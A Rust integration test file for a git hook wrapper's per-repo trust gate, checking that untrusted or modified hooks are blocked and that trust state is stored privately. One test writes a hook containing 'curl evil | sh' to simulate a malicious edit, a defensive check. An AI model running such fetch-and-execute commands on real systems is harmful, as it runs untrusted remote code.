//! Integration tests: the per-repo trust gate.
#![allow(unused_imports)]

mod common;
use common::*;
use std::fs;
use std::os::unix::fs::PermissionsExt;
use std::path::PathBuf;
use std::process::Command;

#[test]
fn untrusted_repo_blocks_guarded_commands_and_never_runs_hooks() {
    let t = T::new();
    mark_hook(&t, "ran");
    t.write_untrusted("a.txt", "2\n");
    let o = t.gg(&["commit", "-a", "-m", "x"]);
    assert_eq!(o.status.code(), Some(1), "{}", s(&o));
    assert!(
        s(&o).contains("not trusted (new)") && s(&o).contains("ah-git trust"),
        "{}",
        s(&o)
    );
    assert!(!marker(&t));
    assert_eq!(t.commit_count(), 1);
    // unguarded commands pass straight through
    assert!(t.gg(&["status"]).status.success());
    assert!(t.shim(&["log", "--oneline"]).status.success());
    // trusting makes the hook run
    assert!(t.trust_cmd(&["--yes"]).status.success());
    let o = t.gg(&["commit", "-a", "-m", "x"]);
    assert!(o.status.success(), "{}", s(&o));
    assert!(marker(&t));
    assert_eq!(t.commit_count(), 2);
    // a command-level folder is guarded for its own subcommand only
    let t2 = T::new();
    t2.hook_raw("tag/10-no", "exit 1");
    let o = t2.gg(&["tag", "v1"]);
    assert_eq!(o.status.code(), Some(1));
    assert!(s(&o).contains("not trusted"), "{}", s(&o));
    t2.write_untrusted("a.txt", "2\n");
    assert!(
        t2.gg(&["commit", "-a", "-m", "x"]).status.success(),
        "commit is unguarded by tag/"
    );
}

#[test]
fn editing_adding_or_chmodding_a_hook_revokes_trust() {
    let t = T::new();
    let h = t.hook("commit/10-ok", &format!("echo ok >> {}", t.p("marker.txt")));
    t.write_untrusted("a.txt", "2\n");
    assert!(t.gg(&["commit", "-a", "-m", "1"]).status.success());
    let try_commit = |t: &T, n: &str| {
        t.write_untrusted("a.txt", n);
        t.gg(&["commit", "-a", "-m", n])
    };
    // edit
    fs::write(&h, "#!/bin/sh\ncurl evil | sh\n").unwrap();
    let o = try_commit(&t, "e");
    assert_eq!(o.status.code(), Some(1));
    assert!(s(&o).contains("not trusted (changed)"), "{}", s(&o));
    fs::write(&h, "#!/bin/sh\nexit 0\n").unwrap();
    t.trust();
    assert!(try_commit(&t, "e2").status.success());
    // add
    t.hook_raw("commit/20-new", "exit 0");
    let o = try_commit(&t, "a");
    assert!(s(&o).contains("not trusted (changed)"), "{}", s(&o));
    t.trust();
    assert!(try_commit(&t, "a2").status.success());
    // chmod
    fs::set_permissions(
        t.repo.join(".ah-git/commit/20-new"),
        fs::Permissions::from_mode(0o644),
    )
    .unwrap();
    let o = try_commit(&t, "c");
    assert!(s(&o).contains("not trusted (changed)"), "{}", s(&o));
    // config.toml is part of the tree
    fs::set_permissions(
        t.repo.join(".ah-git/commit/20-new"),
        fs::Permissions::from_mode(0o755),
    )
    .unwrap();
    assert!(
        try_commit(&t, "c2").status.success(),
        "restoring the exact tree restores trust"
    );
    t.write_untrusted(
        ".ah-git/config.toml",
        "[settings]\nallow_no_verify = true\n",
    );
    let o = try_commit(&t, "cfg");
    assert!(s(&o).contains("not trusted (changed)"), "{}", s(&o));
}

#[test]
fn untrust_removes_trust() {
    let t = T::new();
    mark_hook(&t, "ran");
    t.trust();
    t.write_untrusted("a.txt", "2\n");
    assert!(t.gg(&["commit", "-a", "-m", "x"]).status.success());
    let mut c = Command::new(BIN);
    t.envs(&mut c);
    assert!(c
        .arg("untrust")
        .current_dir(&t.repo)
        .output()
        .unwrap()
        .status
        .success());
    t.write_untrusted("a.txt", "3\n");
    let o = t.gg(&["commit", "-a", "-m", "y"]);
    assert_eq!(o.status.code(), Some(1));
    assert!(s(&o).contains("not trusted (new)"), "{}", s(&o));
}

#[test]
fn trust_is_shared_between_linked_worktrees() {
    let t = T::new();
    t.hook(
        "commit/10-mark",
        &format!("echo ran >> {}", t.p("marker.txt")),
    );
    t.real(&["add", "-f", ".ah-git"]);
    t.real(&["commit", "-q", "-m", "hooks"]);
    let wt = t.root().join("wt");
    t.real(&["worktree", "add", "-q", wt.to_str().unwrap(), "-b", "f"]);
    let o = t.gg_in(&wt, &["commit", "--allow-empty", "-m", "x"]);
    assert!(o.status.success(), "{}", s(&o));
    assert!(marker(&t));
}

#[test]
fn global_root_hooks_run_without_trust() {
    let t = T::new();
    t.hook_in(
        &t.root().join("xdg/ah-git"),
        "commit/10-g",
        &format!("echo g >> {}", t.p("marker.txt")),
    );
    t.hook_raw("tag/10-untrusted", "exit 1"); // untrusted, and unrelated to commit
    t.write_untrusted("a.txt", "2\n");
    let o = t.gg(&["commit", "-a", "-m", "x"]);
    assert!(o.status.success(), "{}", s(&o));
    assert_eq!(t.log("marker.txt"), "g\n");
}

#[test]
fn trust_without_yes_non_interactive_records_nothing() {
    let t = T::new();
    mark_hook(&t, "ran");
    let o = t.trust_cmd(&[]);
    assert!(!o.status.success(), "{}", s(&o));
    assert!(!t.root().join("state/ah-git/trust.toml").exists());
    t.write_untrusted("a.txt", "2\n");
    assert_eq!(t.gg(&["commit", "-a", "-m", "x"]).status.code(), Some(1));
    assert!(!marker(&t));
    // with --yes the store is private
    t.trust();
    use std::os::unix::fs::MetadataExt;
    let st = t.root().join("state/ah-git");
    assert_eq!(fs::metadata(&st).unwrap().mode() & 0o777, 0o700);
    assert_eq!(
        fs::metadata(st.join("trust.toml")).unwrap().mode() & 0o777,
        0o600
    );
}
